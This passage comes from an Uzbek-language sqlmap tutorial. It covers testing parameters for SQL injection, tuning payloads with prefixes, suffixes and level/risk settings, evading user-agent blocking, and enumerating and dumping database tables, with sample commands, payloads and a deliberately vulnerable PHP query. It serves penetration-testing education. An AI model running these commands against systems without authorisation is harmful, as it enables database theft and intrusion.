sqlmap 'http://www.example.com/?id=1' -H 'User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:80.0) Gecko/20100101 Firefox/80.0' -H 'Accept: image/webp,*/*' -H 'Accept-Language: en-US,en;q=0.5' --compressed -H 'Connection: keep-alive' -H 'DNT: 1'
```

SQLMap'ga tekshirish uchun ma'lumot berganimizda, yoki SQLi zaifligi uchun baholash mumkin bo'lgan parametr qiymati, yoki avtomatik parametr topish uchun maxsus variant/kalitlar (masalan, `--crawl`, `--forms` yoki `-g`) bo'lishi shart.

### GET/POST so'rovlar

Eng oddiy stsenariyda, `GET` parametrlar `-u` / `--url` varianti bilan beriladi, oldingi misoldagi kabi. `POST` ma'lumotlarini tekshirish uchun esa `--data` bayrog'idan foydalanish mumkin, quyidagicha:

```
sqlmap 'http://www.example.com/' --data 'uid=1&name=test'
```

Bunday holatlarda, `POST` parametrlari `uid` va `name` SQLi zaifligi uchun tekshiriladi. Masalan, agar bizda `uid` parametri SQLi zaifligiga moyil ekanligi haqida aniq ko'rsatkich bo'lsa, biz testlarni `-p uid` yordamida faqat shu parametrga qisqartirishimiz mumkin. Aks holda, biz buni berilgan ma'lumot ichida maxsus `*` belgisi yordamida belgilashimiz mumkin, quyidagicha:

```
sqlmap 'http://www.example.com/' --data 'uid=1*&name=test'
```

### To'liq HTTP so'rovlar

Agar bizga ko'plab turli header qiymatlari va uzun POST tanasi bilan murakkab HTTP so'rovini belgilash kerak bo'lsa, `-r` bayrog'idan foydalanishimiz mumkin. Bu variant bilan SQLMap'ga butun HTTP so'rovi bitta matn faylida saqlangan "so'rov fayli" (request file) beriladi. Oddiy stsenariyda, bunday HTTP so'rovi maxsus proxy dasturidan (masalan, Burp) olib, so'rov fayliga yozilishi mumkin, quyidagicha:

Burp bilan olingan HTTP so'rovi misoli quyidagicha ko'rinadi:

```
GET /?id=1 HTTP/1.1
Host: www.example.com
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:80.0) Gecko/20100101 Firefox/80.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Connection: close
Upgrade-Insecure-Requests: 1
DNT: 1
If-Modified-Since: Thu, 17 Oct 2019 07:18:26 GMT
If-None-Match: "3147526947"
Cache-Control: max-age=0
```

Burp ichidan HTTP so'rovini qo'lda nusxalab faylga yozishimiz mumkin, yoki Burp ichidagi so'rovga o'ng tugmani bosib **Copy to file** ni tanlashimiz mumkin. HTTP so'rovini to'liq olishning yana bir usuli — bo'limda avvalroq aytilgandek, brauzerdan foydalanib, **Copy > Copy Request Headers** variantini tanlab, so'rovni faylga joylash.

HTTP so'rov fayli bilan SQLMap'ni ishga tushirish uchun `-r` bayrog'ini ishlatamiz, quyidagicha:

```
sqlmap -r req.txt
        ___
       __H__
 ___ ___["]_____ ___ ___  {1.4.9}
|_ -| . [(]     | .'| . |
|___|_  [.]_|_|_|__,|  _|
      |_|V...       |_|   http://sqlmap.org
[*] starting @ 14:32:59 /2020-09-11/
[14:32:59] [INFO] parsing HTTP request from 'req.txt'
[14:32:59] [INFO] testing connection to the target URL
[14:32:59] [INFO] testing if the target URL content is stable
[14:33:00] [INFO] target URL content is stable
```

**Maslahat:** `--data` variantidagi holatga o'xshab, saqlangan so'rov faylida ham biz in'ektsiya qilmoqchi bo'lgan parametrni yulduzcha (`*`) bilan belgilashimiz mumkin, masalan `/?id=*`.

### Maxsus SQLMap so'rovlari

Agar murakkab so'rovlarni qo'lda tuzmoqchi bo'lsak, SQLMap'ni nozik sozlash uchun ko'plab kalit va variantlar mavjud.

Masalan, agar (sessiya) cookie qiymatini `PHPSESSID=ab4530f4a7d10448457fa8b0eadac29c` ga belgilash talab qilinsa, `--cookie` varianti quyidagicha ishlatiladi:

```
sqlmap ... --cookie='PHPSESSID=ab4530f4a7d10448457fa8b0eadac29c'
```

Xuddi shu natijaga `-H/--header` varianti bilan ham erishish mumkin:

```
sqlmap ... -H='Cookie:PHPSESSID=ab4530f4a7d10448457fa8b0eadac29c'
```

Biz xuddi shunday `--host`, `--referer`, va `-A/--user-agent` kabi variantlarga ham qo'llashimiz mumkin, ular bir xil HTTP headerlarining qiymatlarini belgilash uchun ishlatiladi.

Bundan tashqari, `--random-agent` deb nomlangan kalit bor, u User-agent header qiymatini oddiy brauzer qiymatlari bazasidan tasodifiy tanlash uchun yaratilgan. Bu — yodda tutish kerak bo'lgan muhim kalit, chunki tobora ko'proq himoya yechimlari SQLMap'ning taniladigan standart User-agent qiymatini o'z ichiga olgan barcha HTTP trafikni avtomatik ravishda rad etadi (masalan, `User-agent: sqlmap/1.4.9.12#dev (http://sqlmap.org)`). Shu bilan bir qatorda, `--mobile` kaliti xuddi shu header qiymatidan foydalanib smartfonni taqlid qilish uchun ishlatilishi mumkin.

SQLMap standart holatda faqat HTTP parametrlarni nishonga olsa-da, headerlarni SQLi zaifligi uchun tekshirish mumkin. Eng oson usul — "maxsus" in'ektsiya belgisini header qiymatidan keyin belgilash (masalan, `--cookie="id=1*"`). Xuddi shu prinsip so'rovning istalgan boshqa qismiga ham tatbiq etiladi.

Shuningdek, agar `GET` va `POST`dan boshqa muqobil HTTP metodini (masalan, `PUT`) belgilamoqchi bo'lsak, `--method` variantidan foydalanishimiz mumkin, quyidagicha:

```
sqlmap -u www.target.com --data='id=1' --method PUT
```

### Maxsus HTTP so'rovlar

Eng keng tarqalgan form-data `POST` tanasi uslubidan (masalan, `id=1`) tashqari, SQLMap JSON formatida (masalan, `{"id":1}`) va XML formatida (masalan, `<element><id>1</id></element>`) HTTP so'rovlarini ham qo'llab-quvvatlaydi.

Bu formatlar uchun qo'llab-quvvatlash "yumshoq" (relaxed) tarzda amalga oshirilgan; shuning uchun parametr qiymatlari ichida qanday saqlanishi bo'yicha qat'iy cheklovlar yo'q. Agar POST tanasi nisbatan oddiy va qisqa bo'lsa, `--data` varianti yetarli bo'ladi.

Biroq, murakkab yoki uzun POST tanasi holatida, biz yana `-r` variantidan foydalanishimiz mumkin:

```
cat req.txt
HTTP / HTTP/1.0
Host: www.example.com

{
  "data": [{
    "type": "articles",
    "id": "1",
    "attributes": {
      "title": "Example JSON",
      "body": "Just an example",
      "created": "2020-05-22T14:56:29.000Z",
      "updated": "2020-05-22T14:56:28.000Z"
    },
    "relationships": {
      "author": {
        "data": {"id": "42", "type": "user"}
      }
    }
  }]
}
```

```
sqlmap -r req.txt
        ___
       __H__
 ___ ___[(]_____ ___ ___  {1.4.9}
|_ -| . [)]     | .'| . |
|___|_  [']_|_|_|__,|  _|
      |_|V...       |_|   http://sqlmap.org
[*] starting @ 00:03:44 /2020-09-15/
[00:03:44] [INFO] parsing HTTP request from 'req.txt'
JSON data found in HTTP body. Do you want to process it? [Y/n/q]
[00:03:45] [INFO] testing connection to the target URL
[00:03:45] [INFO] testing if the target URL content is stable
[00:03:46] [INFO] testing if HTTP parameter 'JSON type' is dynamic
[00:03:46] [WARNING] HTTP parameter 'JSON type' does not appear to be dynamic
[00:03:46] [WARNING] heuristic (basic) test shows that HTTP parameter 'JSON type' might not be injectable
```

---

## SQLMap xatolarini hal qilish

SQLMap'ni sozlashda yoki HTTP so'rovlari bilan ishlatishda ko'plab muammolarga duch kelishimiz mumkin. Bu bo'limda sababini topish va uni to'g'ri tuzatish uchun tavsiya etilgan mexanizmlarni muhokama qilamiz.

### Xatolarni ko'rsatish

Birinchi qadam odatda `--parse-errors` kalitiga o'tish, bu DBMS xatolarini (agar mavjud bo'lsa) tahlil qilib, ularni dastur bajarilishining bir qismi sifatida ko'rsatadi:

Bu variant bilan, SQLMap avtomatik ravishda DBMS xatosini chop etadi, shu tariqa bizga muammo nimada ekanligi haqida aniqlik berib, uni to'g'ri tuzatishimizga yordam beradi.

```
...SNIP...
[16:09:20] [INFO] testing if GET parameter 'id' is dynamic
[16:09:20] [INFO] GET parameter 'id' appears to be dynamic
[16:09:20] [WARNING] parsed DBMS error message: 'SQLSTATE[42000]: Syntax error or access violation: 1064 You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near '))"',),)((' at line 1'"
[16:09:20] [INFO] heuristic (basic) test shows that GET parameter 'id' might be injectable (possible DBMS: 'MySQL')
[16:09:20] [WARNING] parsed DBMS error message: 'SQLSTATE[42000]: Syntax error or access violation: 1064 You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near ''YzDZJELylInm' at line 1'
...SNIP...
```

### Trafikni saqlash

`-t` varianti butun trafik mazmunini chiqish fayliga saqlaydi:

```
sqlmap -u "http://www.target.com/vuln.php?id=1" --batch -t /tmp/traffic.txt
```

Yuqoridagi chiqishdan ko'rishimiz mumkinki, `/tmp/traffic.txt` fayli endi barcha yuborilgan va qabul qilingan HTTP so'rovlarini o'z ichiga oladi. Shunday qilib, biz endi muammo qayerda yuzaga kelayotganini ko'rish uchun bu so'rovlarni qo'lda tekshirishimiz mumkin.

```
cat /tmp/traffic.txt
HTTP request [#1]:
GET /?id=1 HTTP/1.1
Host: www.example.com
Cache-control: no-cache
Accept-encoding: gzip,deflate
Accept: */*
User-agent: sqlmap/1.4.9 (http://sqlmap.org)
Connection: close

HTTP response [#1] (200 OK):
Date: Thu, 24 Sep 2020 14:12:50 GMT
Server: Apache/2.4.41 (Ubuntu)
Vary: Accept-Encoding
Content-Encoding: gzip
Content-Length: 914
Connection: close
Content-Type: text/html; charset=UTF-8
URI: http://www.example.com:80/?id=1
<!DOCTYPE html>
<html lang="en">
...SNIP...
```

### Keng tafsilotli (Verbose) chiqish

Yana bir foydali bayroq — bu konsol chiqishining tafsilotlilik (verbosity) darajasini oshiruvchi `-v` varianti:

```
sqlmap -u "http://www.target.com/vuln.php?id=1" -v 6 --batch
```

Ko'rib turganimizdek, `-v 6` varianti barcha xatolar va to'liq HTTP so'rovini terminalga to'g'ridan-to'g'ri chop etadi, shunday qilib biz SQLMap qilayotgan hamma narsani real vaqtda kuzatib borishimiz mumkin.

```
[16:17:40] [DEBUG] cleaning up configuration parameters
[16:17:40] [DEBUG] setting the HTTP timeout
[16:17:40] [DEBUG] setting the HTTP User-Agent header
[16:17:40] [DEBUG] creating HTTP requests opener object
[16:17:40] [DEBUG] resolving hostname 'www.example.com'
[16:17:40] [INFO] testing connection to the target URL
[16:17:40] [TRAFFIC OUT] HTTP request [#1]:
GET /?id=1 HTTP/1.1
Host: www.example.com
Cache-control: no-cache
Accept-encoding: gzip,deflate
Accept: */*
User-agent: sqlmap/1.4.9 (http://sqlmap.org)
Connection: close

[16:17:40] [DEBUG] declared web page charset 'utf-8'
[16:17:40] [TRAFFIC IN] HTTP response [#1] (200 OK):
Date: Thu, 24 Sep 2020 14:17:40 GMT
Server: Apache/2.4.41 (Ubuntu)
...
```

### Proxy ishlatish

Nihoyat, biz butun trafikni (MiTM) proxy orqali (masalan, Burp) yo'naltirish uchun `--proxy` variantidan foydalanishimiz mumkin. Bu barcha SQLMap trafigini Burp orqali yo'naltiradi, shunday qilib biz keyinchalik barcha so'rovlarni qo'lda tekshirishimiz, ularni takrorlashimiz va Burp'ning bu so'rovlar bilan barcha funksiyalaridan foydalanishimiz mumkin.

---

## Hujumni nozik sozlash (Attack Tuning)

Ko'pchilik holatlarda, SQLMap berilgan nishon tafsilotlari bilan qo'shimcha sozlashsiz ishlashi kerak. Shunga qaramay, SQLMap'ga aniqlash bosqichida yordam berish uchun SQLi in'ektsiya urinishlarini nozik sozlash variantlari mavjud. Nishonga yuborilgan har bir payload quyidagilardan iborat:

- **vector** (masalan, `UNION ALL SELECT 1,2,VERSION()`): payloadning asosiy qismi, nishonda bajarilishi kerak bo'lgan foydali SQL kodini olib yuradi.
- **boundaries** (masalan, `'<vector>-- -`): zaif SQL ifodasiga vektorni to'g'ri in'ektsiya qilish uchun ishlatiladigan prefiks va suffiks shakllanishlari.

### Prefix/Suffix

Kamdan-kam hollarda, oddiy SQLMap bajarilishi qamrab olmagan maxsus prefiks va suffiks qiymatlari talab qilinadi. Bunday bajarilishlar uchun `--prefix` va `--suffix` variantlaridan quyidagicha foydalanish mumkin:

```
sqlmap -u "www.example.com/?q=test" --prefix="%'))" --suffix="-- -"
```

Bu barcha vektor qiymatlarini statik prefiks `%'))` va suffiks `-- -` orasida yopib qo'yishga olib keladi.

Masalan, agar nishondagi zaif kod quyidagicha bo'lsa:

```php
$query = "SELECT id,name,surname FROM users WHERE id LIKE (('" . $_GET["q"] . "')) LIMIT 0,1";
$result = mysqli_query($link, $query);
```

`%'))` prefiksi va `-- -` suffiksi bilan chegaralangan `UNION ALL SELECT 1,2,VERSION()` vektori nishonda quyidagi (to'g'ri) SQL ifodasiga olib keladi:

```sql
SELECT id,name,surname FROM users WHERE id LIKE (('test%')) UNION ALL SELECT 1,2,VERSION()-- -')) LIMIT 0,1
```

### Level/Risk

Standart holatda, SQLMap eng keng tarqalgan chegaralar (ya'ni, prefiks/suffiks juftliklar) to'plamini, zaif nishon holatida yuqori muvaffaqiyat ehtimoliga ega vektorlar bilan birlashtiradi. Shunga qaramay, foydalanuvchilar uchun SQLMap'ga allaqachon kiritilgan kattaroq chegaralar va vektorlar to'plamidan foydalanish imkoniyati mavjud.

Bunday talablar uchun `--level` va `--risk` variantlari ishlatilishi kerak:

- **`--level`** (`1-5`, standart `1`) — muvaffaqiyat ehtimoliga asoslanib, ishlatiladigan vektorlar va chegaralarning ikkalasini ham kengaytiradi (ya'ni, ehtimol qanchalik past bo'lsa, daraja shunchalik yuqori bo'ladi).
- **`--risk`** (`1-3`, standart `1`) — nishon tomonida muammo keltirib chiqarish riskiga asoslanib (ya'ni, ma'lumotlar bazasi yozuvini yo'qotish yoki xizmat ko'rsatishni rad etish riski), ishlatiladigan vektorlar to'plamini kengaytiradi.

Turli `--level` va `--risk` qiymatlari uchun ishlatilgan chegaralar va payloadlar o'rtasidagi farqlarni tekshirishning eng yaxshi usuli — tafsilotlilik darajasini belgilash uchun `-v` variantidan foydalanish. Tafsilotlilik 3 yoki undan yuqori bo'lganda (masalan, `-v 3`), ishlatilgan `[PAYLOAD]`ni o'z ichiga olgan xabarlar ko'rsatiladi, quyidagicha:

```
sqlmap -u www.example.com/?id=1 -v 3 --level=5
...SNIP...
[14:17:07] [PAYLOAD] 1) AND 5907=7031-- AuiO
[14:17:07] [PAYLOAD] 1) AND 7891=5700 AND (3236=3236
...SNIP...
[14:17:07] [PAYLOAD] 1' IN BOOLEAN MODE) AND 1847=8795#
```

Boshqa tomondan, standart `--level` qiymati bilan ishlatiladigan payloadlar ancha kichikroq chegaralar to'plamiga ega:

```
sqlmap -u www.example.com/?id=1 -v 3
...SNIP...
[14:20:36] [PAYLOAD] 1) AND 2678=8644 AND (3836=3836
[14:20:36] [PAYLOAD] 1 AND 7496=4313
[14:20:36] [PAYLOAD] 1 AND 7036=6691-- DmQN
[14:20:36] [PAYLOAD] 1') AND 9393=3783 AND ('SgYz'='SgYz
[14:20:36] [PAYLOAD] 1' AND 6214=3411 AND 'BhwY'='BhwY
```

Payloadlar soniga kelsak, standart holatda (ya'ni, `--level=1 --risk=1`) bitta parametrni tekshirish uchun ishlatiladigan payloadlar soni **72** taga yetadi, eng batafsil holatda (`--level=5 --risk=3`) esa payloadlar soni **7,865** taga ortadi.

SQLMap allaqachon eng keng tarqalgan chegaralar va vektorlarni tekshirish uchun nozik sozlangani uchun, oddiy foydalanuvchilarga bu variantlarga tegmaslik tavsiya etiladi, chunki bu butun aniqlash jarayonini sezilarli darajada sekinlashtiradi. Shunga qaramay, SQLi zaifliklarining maxsus holatlarida, `OR` payloadlaridan foydalanish SHART bo'lgan hollarda (masalan, login sahifalarida), biz risk darajasini o'zimiz ko'tarishimiz kerak bo'lishi mumkin.

Buning sababi shundaki, `OR` payloadlari standart bajarilishda tabiatan xavflidir, chunki ostidagi zaif SQL ifodalari (kamroq tarqalgan bo'lsa-da) faol ravishda ma'lumotlar bazasi mazmunini o'zgartirishi mumkin (masalan, `DELETE` yoki `UPDATE`).

### Ilg'or nozik sozlash

Aniqlash mexanizmini yanada nozik sozlash uchun, kalit va variantlarning katta to'plami mavjud. Oddiy holatlarda, SQLMap bularni ishlatishni talab qilmaydi. Shunga qaramay, kerak bo'lganda ishlatishimiz uchun ular bilan tanish bo'lishimiz kerak.

**Status kodlari** — masalan, ko'p dinamik mazmunga ega katta nishon javobi bilan ishlashda, TRUE va FALSE javoblar o'rtasidagi nozik farqlar aniqlash maqsadida ishlatilishi mumkin. Agar TRUE va FALSE javoblari o'rtasidagi farqni HTTP kodlarida ko'rish mumkin bo'lsa (masalan, TRUE uchun `200`, FALSE uchun `500`), `--code` varianti TRUE javoblarining aniqlanishini aniq HTTP kodiga (masalan, `--code=200`) belgilash uchun ishlatilishi mumkin.

**Sarlavhalar (Titles)** — agar javoblar o'rtasidagi farqni HTTP sahifa sarlavhalarini tekshirish orqali ko'rish mumkin bo'lsa, `--titles` kaliti aniqlash mexanizmini `<title>` HTML tegining mazmuniga asoslangan solishtirish qilishga yo'naltirish uchun ishlatilishi mumkin.

**Satrlar (Strings)** — agar TRUE javoblarida ma'lum bir satr qiymati paydo bo'lsa (masalan, `success`), FALSE javoblarida esa bo'lmasa, `--string` varianti aniqlashni faqat shu bitta qiymatning paydo bo'lishiga (masalan, `--string=success`) asoslash uchun ishlatilishi mumkin.

**Faqat matn (Text-only)** — ko'plab yashirin mazmun bilan ishlashda, masalan, ma'lum HTML sahifa xatti-harakati teglari (masalan, `<script>`, `<style>`, `<meta>` va h.k.), biz `--text-only` kalitidan foydalanishimiz mumkin, bu barcha HTML teglarini olib tashlaydi va solishtirishni faqat matnli (ya'ni, ko'rinadigan) mazmunga asoslaydi.

**Texnikalar (Techniques)** — ba'zi maxsus holatlarda, ishlatiladigan payloadlarni faqat ma'lum bir turga qisqartirishimiz kerak bo'ladi. Masalan, agar vaqtga asoslangan ko'r payloadlar javob tugashi (timeout) shaklida muammo keltirib chiqarayotgan bo'lsa, yoki maxsus SQLi payload turini majburlashni xohlasak, `--technique` varianti ishlatiladigan SQLi texnikasini belgilashi mumkin.

Masalan, agar vaqtga asoslangan ko'r va zanjirlangan (stacking) SQLi payloadlarini o'tkazib yuborib, faqat boolean-based blind, error-based va UNION-query payloadlarini tekshirmoqchi bo'lsak, biz bu texnikalarni `--technique=BEU` bilan belgilashimiz mumkin.

### UNION SQLi nozik sozlash

Ba'zi hollarda, `UNION` SQLi payloadlari ishlashi uchun foydalanuvchi tomonidan qo'shimcha ma'lumot talab qiladi. Agar biz zaif SQL so'rovining aniq ustunlar sonini qo'lda topa olsak, bu sonni SQLMap'ga `--union-cols` varianti (masalan, `--union-cols=17`) bilan berishimiz mumkin. Agar SQLMap tomonidan ishlatiladigan standart "soxta" to'ldiruvchi qiymatlar — `NULL` va tasodifiy butun son — zaif SQL so'rovi natijalaridan qiymatlar bilan mos kelmasa, biz o'rniga muqobil qiymat belgilashimiz mumkin (masalan, `--union-char='a'`).

Bundan tashqari, agar `UNION` so'rovining oxirida `FROM <table>` shaklida qo'shimcha (masalan, Oracle holatida) talab qilinsa, biz buni `--union-from` varianti (masalan, `--union-from=users`) bilan belgilashimiz mumkin.

To'g'ri `FROM` qo'shimchasini avtomatik ravishda ishlata olmaslik, uning ishlatilishidan oldin DBMS nomini aniqlay olmaslik sababli bo'lishi mumkin.

---

## Ma'lumotlar bazasini sanab chiqish (Enumeration)

Enumeration (sanab chiqish) — SQL in'ektsiya hujumining markaziy qismi hisoblanadi, bu nishon qilingan SQLi zaifligini muvaffaqiyatli aniqlash va eksplutatsiya qilinishini tasdiqlagandan so'ng darhol amalga oshiriladi. Bu zaif ma'lumotlar bazasidagi barcha mavjud ma'lumotlarni qidirish va olish (ya'ni, chiqarib olish) dan iborat.

### SQLMap ma'lumot chiqarib olishi

Shu maqsad uchun, SQLMap barcha qo'llab-quvvatlanadigan DBMS'lar uchun oldindan belgilangan so'rovlar to'plamiga ega, bu yerda har bir yozuv kerakli mazmunni olish uchun nishonda bajarilishi kerak bo'lgan SQL'ni ifodalaydi. Masalan, MySQL DBMS uchun `queries.xml` dan parchalarni quyida ko'rishimiz mumkin:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<root>
    <dbms value="MySQL">
        <cast query="CAST(%s AS NCHAR)"/>
        <length query="CHAR_LENGTH(%s)"/>
        <isnull query="IFNULL(%s,' ')"/>
        ...SNIP...
        <banner query="VERSION()"/>
        <current_user query="CURRENT_USER()"/>
        <current_db query="DATABASE()"/>
        <hostname query="@@HOSTNAME"/>
        <table_comment query="SELECT table_comment FROM INFORMATION_SCHEMA.TABLES WHERE table_schema='%s' AND table_name='%s'"/>
        <column_comment query="SELECT column_comment FROM INFORMATION_SCHEMA.COLUMNS WHERE table_schema='%s' AND table_name='%s' AND column_name='%s'"/>
        <is_dba query="(SELECT super_priv FROM mysql.user WHERE user='%s' LIMIT 0,1)='Y'"/>
        <check_udf query="(SELECT name FROM mysql.func WHERE name='%s' LIMIT 0,1)='%s'"/>
        <users>
            <inband query="SELECT grantee FROM INFORMATION_SCHEMA.USER_PRIVILEGES" query2="SELECT user FROM mysql.user" query3="SELECT username FROM DATA_DICTIONARY.CUMULATIVE_USER_STATS"/>
            <blind query="SELECT DISTINCT(grantee) FROM INFORMATION_SCHEMA.USER_PRIVILEGES LIMIT %d,1" query2="SELECT DISTINCT(user) FROM mysql.user LIMIT %d,1" query3="SELECT DISTINCT(username) FROM DATA_DICTIONARY.CUMULATIVE_USER_STATS LIMIT %d,1" count="SELECT COUNT(DISTINCT(grantee)) FROM INFORMATION_SCHEMA.USER_PRIVILEGES" count2="SELECT COUNT(DISTINCT(user)) FROM mysql.user" count3="SELECT COUNT(DISTINCT(username)) FROM DATA_DICTIONARY.CUMULATIVE_USER_STATS"/>
        </users>
    ...SNIP...
```

Masalan, agar foydalanuvchi MySQL DBMS'ga asoslangan nishon uchun "banner"ni olmoqchi bo'lsa (kalit `--banner`), bu maqsad uchun `VERSION()` so'rovi ishlatiladi.

Joriy foydalanuvchi nomini olish holatida (kalit `--current-user`), `CURRENT_USER()` so'rovi ishlatiladi.

Yana bir misol — barcha foydalanuvchi nomlarini olish (ya'ni, `<users>` tegi). Vaziyatga qarab ikkita so'rov ishlatiladi. `inband` deb belgilangan so'rov barcha ko'r-bo'lmagan (non-blind) vaziyatlarda ishlatiladi (ya'ni, UNION-so'rov va error-based SQLi), bu yerda so'rov natijalari javobning o'zida kutiladi. `blind` deb belgilangan so'rov esa barcha ko'r vaziyatlar uchun ishlatiladi, bunda ma'lumot qator-qator, ustun-ustun va bit-bit chiqarib olinishi kerak.

### Asosiy ma'lumotlar bazasini sanash

Odatda, SQLi zaifligi muvaffaqiyatli aniqlangandan so'ng, biz ma'lumotlar bazasidan asosiy tafsilotlarni sanashni boshlashimiz mumkin, masalan zaif nishonning hostname'i (`--hostname`), joriy foydalanuvchi nomi (`--current-user`), joriy ma'lumotlar bazasi nomi (`--current-db`), yoki parol xeshlari (`--passwords`). Agar SQLi avval aniqlangan bo'lsa, SQLMap aniqlashni o'tkazib yuborib, to'g'ridan-to'g'ri DBMS'ni sanash jarayonini boshlaydi.

Sanash odatda asosiy ma'lumotni olish bilan boshlanadi:

- Ma'lumotlar bazasi versiyasi banneri (kalit `--banner`)
- Joriy foydalanuvchi nomi (kalit `--current-user`)
- Joriy ma'lumotlar bazasi nomi (kalit `--current-db`)
- Joriy foydalanuvchi DBA (administrator) huquqlariga egami yoki yo'qligini tekshirish (kalit `--is-dba`)

Quyidagi SQLMap komandasi yuqoridagilarning barchasini bajaradi:

```
sqlmap -u "http://www.example.com/?id=1" --banner --current-user --current-db --is-dba
...SNIP...
[13:30:57] [INFO] resuming back-end DBMS 'mysql'
[13:30:57] [INFO] testing connection to the target URL
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: id (GET)
    Type: boolean-based blind
    ...
---
[13:30:57] [INFO] the back-end DBMS is MySQL
[13:30:57] [INFO] fetching banner
web application technology: PHP 5.2.6, Apache 2.2.9
back-end DBMS: MySQL >= 5.0
banner: '5.1.41-3~bpo50+1'
[13:30:58] [INFO] fetching current user
current user: 'root@%'
[13:30:58] [INFO] fetching current database
current database: 'testdb'
[13:30:58] [INFO] testing if current user is DBA
[13:30:58] [INFO] fetching current user
current user is DBA: True
[13:30:58] [INFO] fetched data logged to text files under '/home/user/.local/share/sqlmap/output/www.example.com'
[*] ending @ 13:30:58 /2020-09-17/
```

Yuqoridagi misoldan ko'rishimiz mumkinki, ma'lumotlar bazasi versiyasi ancha eski (MySQL 5.1.41 — 2009-yil noyabridan), joriy foydalanuvchi nomi `root`, joriy ma'lumotlar bazasi nomi esa `testdb`.

> **Izoh:** Ma'lumotlar bazasi kontekstidagi `root` foydalanuvchisi, ko'pchilik holatda, OS'ning "root" foydalanuvchisi bilan hech qanday aloqasi yo'q — faqat DBMS kontekstida imtiyozli foydalanuvchini ifodalaydi. Bu asosan DB foydalanuvchisi ma'lumotlar bazasi kontekstida hech qanday cheklovga ega bo'lmasligini anglatadi, OS huquqlari esa (masalan, fayl tizimiga istalgan joyga yozish) minimal bo'lishi kerak, hech bo'lmaganda so'nggi joylashtirishlarda. Xuddi shu prinsip umumiy 'DBA' roli uchun ham tatbiq etiladi.

### Jadvallarni sanash

Eng keng tarqalgan stsenariyda, joriy ma'lumotlar bazasi nomini (ya'ni, `testdb`) topgandan so'ng, jadval nomlarini olish `--tables` varianti va DB nomini `-D testdb` bilan belgilash orqali amalga oshiriladi, quyidagicha:

```
sqlmap -u "http://www.example.com/?id=1" --tables -D testdb
...SNIP...
[13:59:24] [INFO] fetching tables for database: 'testdb'
Database: testdb
[4 tables]
+---------------+
| member        |
| data          |
| international |
| users         |
+---------------+
```

Qiziqtirgan jadval nomini topgandan so'ng, uning mazmunini olish `--dump` variantidan foydalanib va jadval nomini `-T users` bilan belgilash orqali amalga oshirilishi mumkin, quyidagicha:

```
sqlmap -u "http://www.example.com/?id=1" --dump -T users -D testdb
...SNIP...
Database: testdb
Table: users
[4 entries]
+----+--------+------------+
| id | name   | surname    |
+----+--------+------------+
| 1  | luther | blisset    |
| 2  | fluffy | bunny      |
| 3  | wu     | ming       |
| 4  | NULL   | nameisnull |
+----+--------+------------+
[14:07:18] [INFO] table 'testdb.users' dumped to CSV file '/home/user/.local/share/sqlmap/output/www.example.com/dump/testdb/users.csv'
```

Konsol chiqishi jadval formatlangan CSV formatida lokal faylga, `users.csv`ga, "dump" (ko'chirib) qilinganini ko'rsatadi.

**Maslahat:** Standart CSV'dan tashqari, biz chiqish formatini `--dump-format` varianti bilan HTML yoki SQLite'ga belgilashimiz mumkin, shunday qilib keyinchalik DB'ni SQLite muhitida qo'shimcha tekshirishimiz mumkin.

### Jadval/Qator sanash

Ko'p ustun va/yoki qatorli katta jadvallar bilan ishlashda, biz `-C` varianti bilan ustunlarni belgilashimiz mumkin (masalan, faqat `name` va `surname` ustunlari):

```
sqlmap -u "http://www.example.com/?id=1" --dump -T users -D testdb -C name,surname
...SNIP...
Database: testdb
Table: users
[4 entries]
+--------+------------+
| name   | surname    |
+--------+------------+
| luther | blisset    |
| fluffy | bunny      |
| wu     | ming       |
| NULL   | nameisnull |
+--------+------------+
```

Qatorlarni jadval ichidagi tartib raqamlariga (ordinal number) asoslanib qisqartirish uchun, biz qatorlarni `--start` va `--stop` variantlari bilan belgilashimiz mumkin (masalan, 2-yozuvdan 3-yozuvgacha boshlash), quyidagicha:

```
sqlmap -u "http://www.example.com/?id=1" --dump -T users -D testdb --start=2 --stop=3
...SNIP...
Database: testdb
Table: users
[2 entries]
+----+--------+---------+
| id | name   | surname |
+----+--------+---------+
| 2  | fluffy | bunny   |
| 3  | wu     | ming    |
+----+--------+---------+
```

### Shartli sanash (Conditional Enumeration)

Agar ma'lum bir WHERE shartiga (masalan, `name LIKE 'f%'`) asoslangan ma'lum qatorlarni olish talab qilinsa, biz `--where` variantidan foydalanishimiz mumkin, quyidagicha:

```
sqlmap -u "http://www.example.com/?id=1" --dump -T users -D testdb --where="name LIKE 'f%'"
...SNIP...
Database: testdb
Table: users
[1 entry]
+----+--------+---------+
| id | name   | surname |
+----+--------+---------+
| 2  | fluffy | bunny   |
+----+--------+---------+
```

### To'liq DB sanash

Mazmunni bitta jadval asosida olish o'rniga, biz `-T` variantini butunlay o'tkazib yuborib (masalan, `--dump -D testdb`), qiziqtirgan ma'lumotlar bazasidagi barcha jadvallarni olishimiz mumkin. Shunchaki `-T` bilan jadvalni belgilamasdan `--dump` kalitidan foydalanish orqali, joriy ma'lumotlar bazasining barcha mazmuni olinadi. `--dump-all` kalitiga kelsak, barcha ma'lumotlar bazalaridan barcha mazmun olinadi.

Bunday hollarda, foydalanuvchiga `--exclude-sysdbs` kalitini (masalan, `--dump-all --exclude-sysdbs`) qo'shish ham tavsiya etiladi, bu SQLMap'ga tizim ma'lumotlar bazalaridan mazmunni olishni o'tkazib yuborishni buyuradi, chunki bu odatda penetration testerlar uchun kam qiziqish uyg'otadi.

### Ilg'or ma'lumotlar bazasini sanash

Endi SQLMap bilan ma'lumotlar bazasini sanashning asoslarini qamrab olganimizdan so'ng, bu bo'limda qiziqtirgan ma'lumotlarni yanada sanash uchun ko'proq ilg'or texnikalarni qamrab olamiz.

**DB sxemasini sanash** — agar biz ma'lumotlar bazasi arxitekturasining to'liq umumiy ko'rinishiga ega bo'lish uchun barcha jadvallarning tuzilishini olmoqchi bo'lsak, biz `--schema` kalitidan foydalanishimiz mumkin:

```
sqlmap -u "http://www.example.com/?id=1" --schema
...SNIP...
Database: master
Table: log
[3 columns]
+--------+--------------+
| Column | Type         |
+--------+--------------+
| date   | datetime     |
